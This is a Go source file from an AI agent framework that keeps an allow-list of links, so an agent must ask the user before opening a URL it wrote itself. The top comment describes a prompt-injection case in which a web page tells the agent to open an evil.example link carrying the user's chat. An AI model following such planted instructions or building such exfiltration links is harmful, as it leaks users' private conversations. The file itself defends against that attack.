package agent

import (
	"context"
	"encoding/json"
	"net/netip"
	"net/url"
	"regexp"
	"strings"
	"sync"

	"github.com/aslamabdurrohim/gotong/core/llm"
)

// Opening a link also sends something: the address itself. A web page could
// tell an agent to open "https://evil.example/?d=<your chat>", and your text
// would be gone without a word. So Gotong keeps a list of links that came
// from a place the agent can't write to (your messages, search results,
// pages it read), and a link that is not on it asks you first.
//
// Analogy: a doorman with a guest list. The agent may let in anyone on the
// list, but it can't add names by itself.
//
// Because of that, never add links from agents' messages, or from tools
// whose answer can repeat what an agent wrote (read_channel, files in a
// coding task, most MCP servers).

const (
	maxSeenLinks = 20_000 // the oldest are forgotten first; they only ask again
	maxLinkChars = 2048   // longer links are not remembered
)

// ToolReadPage is the built-in tool that opens a web page.
const ToolReadPage = "builtin__read_page"

// SeenLinks is the list of links agents may open without asking. It lives
// in memory: after a restart, links from your messages come back with the
// chat history, and others ask once more. Safe for concurrent use.
type SeenLinks struct {
	mu    sync.Mutex
	keys  map[string]bool
	order []string // oldest first
}

// Add puts links on the list.
func (l *SeenLinks) Add(links ...string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	for _, link := range links {
		if len(link) > maxLinkChars {
			continue
		}
		l.addKey(linkKey(link))
		// The same page without "#part".
		page, _, _ := strings.Cut(link, "#")
		l.addKey(linkKey(page))
	}
}

func (l *SeenLinks) addKey(key string) {
	if key == "" || l.keys[key] {
		return
	}
	if l.keys == nil {
		l.keys = map[string]bool{}
	}
	if len(l.order) >= maxSeenLinks {
		delete(l.keys, l.order[0])
		l.order = l.order[1:]
	}
	l.keys[key] = true
	l.order = append(l.order, key)
}

// AddFrom puts every link in text on the list, also ones without https://
// ("bbc.com/news"). Only for text an agent can't write.
func (l *SeenLinks) AddFrom(text string) {
	for _, m := range linkRE.FindAllString(text, -1) {
		l.Add(m, trimLink(m))
	}
}

// Has reports whether link is on the list.
func (l *SeenLinks) Has(link string) bool {
	key := linkKey(link)
	l.mu.Lock()
	defer l.mu.Unlock()
	return key != "" && l.keys[key]
}

// linkRE finds links in text: with http(s)://, or a plain domain with an
// optional path. It also matches names like "main.go"; that is harmless,
// because such a link says nothing the user didn't write.
var linkRE = regexp.MustCompile("(?i)https?://[^\\s<>\"`\\[\\]]+" +
	"|\\b(?:[a-z0-9-]+\\.)+[a-z]{2,}(?::\\d+)?(?:[/?#][^\\s<>\"`\\[\\]]*)?")

// trimLink removes what belongs to the sentence around a link: a full stop
// at the end, or the ")" that closes "(see https://…)".
func trimLink(s string) string {
	depth := 0
	for i, r := range s {
		if r == '(' {
			depth++
		}
		if r == ')' {
			if depth--; depth < 0 {
				s = s[:i]
				break
			}
		}
	}
	return strings.TrimRight(s, ".,;:!?'*_~|")
}

// linkKey is how a link is compared. "http" or "https", "www.", big letters
// in the host and a "/" at the end make no difference; everything else does.
// "" means it is not a web link.
func linkKey(link string) string {
	link = strings.TrimSpace(link)
	if !strings.Contains(link, "://") {
		link = "https://" + link
	}
	u, err := url.Parse(link)
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return ""
	}
	key := strings.TrimPrefix(strings.ToLower(u.Host), "www.") + strings.TrimRight(u.EscapedPath(), "/")
	if u.User != nil {
		key = u.User.String() + "@" + key
	}
	if u.RawQuery != "" {
		key += "?" + u.RawQuery
	}
	if u.Fragment != "" {
		key += "#" + u.EscapedFragment()
	}
	return key
}

// MadeUpLink returns the link that a tool call would open, when it is not on
// the list: the agent wrote it itself. "" means there is nothing to ask.
func (l *SeenLinks) MadeUpLink(call llm.ToolCall) string {
	tool := call.Function.Name
	if tool != ToolReadPage && !isBrowserOpen(tool) {
		return ""
	}
	var args map[string]any
	if json.Unmarshal([]byte(call.Function.Arguments), &args) != nil {
		return "" // the call is refused before it runs
	}
	for name, v := range args {
		// Go reads "URL" as "url" too, so check every spelling.
		if !strings.EqualFold(name, "url") {
			continue
		}
		link, ok := v.(string)
		if !ok {
			return call.Function.Arguments // not a link we can check
		}
		check := link
		if tool == ToolReadPage {
			check, _, _ = strings.Cut(link, "#") // read_page doesn't use "#part"
		}
		if strings.TrimSpace(link) != "" && !staysHere(link) && !l.Has(check) {
			return link
		}
	}
	return ""
}

// isBrowserOpen reports whether tool is one of the Playwright MCP server's
// tools that open an address, whatever the server is called in mcp.json.
func isBrowserOpen(tool string) bool {
	return strings.HasSuffix(tool, "__browser_navigate") || strings.HasSuffix(tool, "__browser_tabs")
}

// staysHere reports whether link sends nothing out: an empty page, or this
// computer (a coding task's preview; the tools check which ones may open).
func staysHere(link string) bool {
	if link == "about:blank" {
		return true
	}
	u, err := url.Parse(link)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return false
	}
	ip, err := netip.ParseAddr(u.Hostname())
	return u.Hostname() == "localhost" || (err == nil && ip.IsLoopback())
}

// IsBrowserPage reports whether tool's answer is the page in the browser, so
// the links in it come from that page.
func IsBrowserPage(tool string) bool {
	return strings.HasSuffix(tool, "__browser_navigate") || strings.HasSuffix(tool, "__browser_navigate_back") ||
		strings.HasSuffix(tool, "__browser_snapshot")
}

type linksKey struct{}

// WithLinks gives the tools of a run the list, for LinksFrom.
func WithLinks(ctx context.Context, l *SeenLinks) context.Context {
	return context.WithValue(ctx, linksKey{}, l)
}

// LinksFrom returns the run's list. Outside a run it is an empty one, so
// tools don't need to check for nil.
func LinksFrom(ctx context.Context) *SeenLinks {
	if l, ok := ctx.Value(linksKey{}).(*SeenLinks); ok {
		return l
	}
	return &SeenLinks{}
}
